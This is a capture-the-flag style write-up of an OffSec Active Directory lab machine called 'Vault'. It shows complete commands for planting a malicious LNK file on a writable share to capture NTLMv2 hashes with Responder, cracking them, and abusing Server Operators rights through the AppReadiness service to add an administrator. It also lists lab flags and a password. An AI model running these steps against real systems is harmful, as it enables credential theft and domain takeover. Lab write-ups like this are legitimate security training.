# Lab Report - Vault


# Overview 
---
- **Difficulty**: Hard
- **Community Rating**: Hard
- **Platform**: Windows - Active Directory
- **Link**: https://portal.offsec.com/machine/vault-33015/overview/details

## Resolution Summary 
---
Guest access allowed us to identify a writable SMB share, in which we uploaded a malicious LNK file, leading to NTLMv2 hash capture and then credentialed access to to the domain after cracking the hash. Afterwards, the compromised user was a member of the `Server Operators` group, which we abused to gain SYSTEM-level command execution by compromising a service running under SYSTEM's security context. 

# Walkthrough
---
- Starting without any credentials, we enumerated SMB shares as `guest` and discovered a writable share named `DocumentsShare`:
```bash
nxc smb 192.168.194.172 -u 'guest' -p '' --shares
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Knowing that, we decided to upload a malicious LNK file in order to trigger an authentication attempt to an SMB server we control and steal the user's NTLMv2 hash.
- First, we set up the listener: 
```bash
sudo responder -I tun0 -A
```

- Next, we uploaded a malicious LNK file on the writable share `DocumentsShare`:
```bash
python3 lnkbomb.py -t 192.168.194.172 -a 192.168.45.210 -s DocumentsShare -u guest -p '' --windows -n DC
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- Afterwards, we caught the NTLMv2 hash of the `anirudh` user: 
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- We cracked the hash and recovered the user's cleartext password, allowing us to gain a credentialed access to the AD domain: 
```bash
hashcat -m 5600 hash.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Following that, we collected bloodhound data with the aim of discovering attack paths that would allow us to further our access inside the domain: 
```bash
nxc ldap 192.168.194.172 -u 'anirudh' -p 'SecureHM' --bloodhound --collection all --dns-server 192.168.194.172
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- We noticed that our compromised user `anirudh` was a member of the `Server Operators` group (as well as the `Remote Management Users` group), which can be abused to gain SYSTEM-level command execution. 
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- First, we gained a shell session over WinRM: 
```bash
evil-winrm -i 192.168.194.172 -u 'anirudh' -p 'SecureHM'
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Next, we confirmed that we had both `SeBackupPrivilege` and `SeRestorePrivilege` enabled: 
```powershell
whoami /priv
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Afterwards, we decided to abuse the `AppReadiness` service in order to add a new administrator user.
- First, we confirmed that `AppReadiness` service was running under SYSTEM's security context: 
```powershell
cmd /c sc qc AppReadiness
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Following that, we began by creating a new user and confirmed that the operation was successfull: 
```powershell
cmd /c sc config AppReadiness binpath="cmd /c net user hacker Password123! /add"
cmd /c sc stop AppReadiness
cmd /c sc start AppReadiness
net users
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Then we added him to the administrators' group: 
```powershell
cmd /c sc config AppReadiness binpath="cmd /c net localgroup administrators hacker /add"
cmd /c sc stop AppReadiness
cmd /c sc start AppReadiness
net localgroup administrators
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Finally, we gained a shell session as our new admin user `hacker` and retrieved the flags: 
```bash
evil-winrm -i 192.168.194.172 -u 'hacker' -p 'Password123!'
cat C:\Users\anirudh\Desktop\local.txt; cat C:\Users\Administrator\Desktop\proof.txt; whoami; ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


# Trophy 
---
**local.txt → `88e38eb4202beb8b55ee40c7dd074615`**  

**proof.txt → `2379a6be23a7c217443c6916a3868565`**
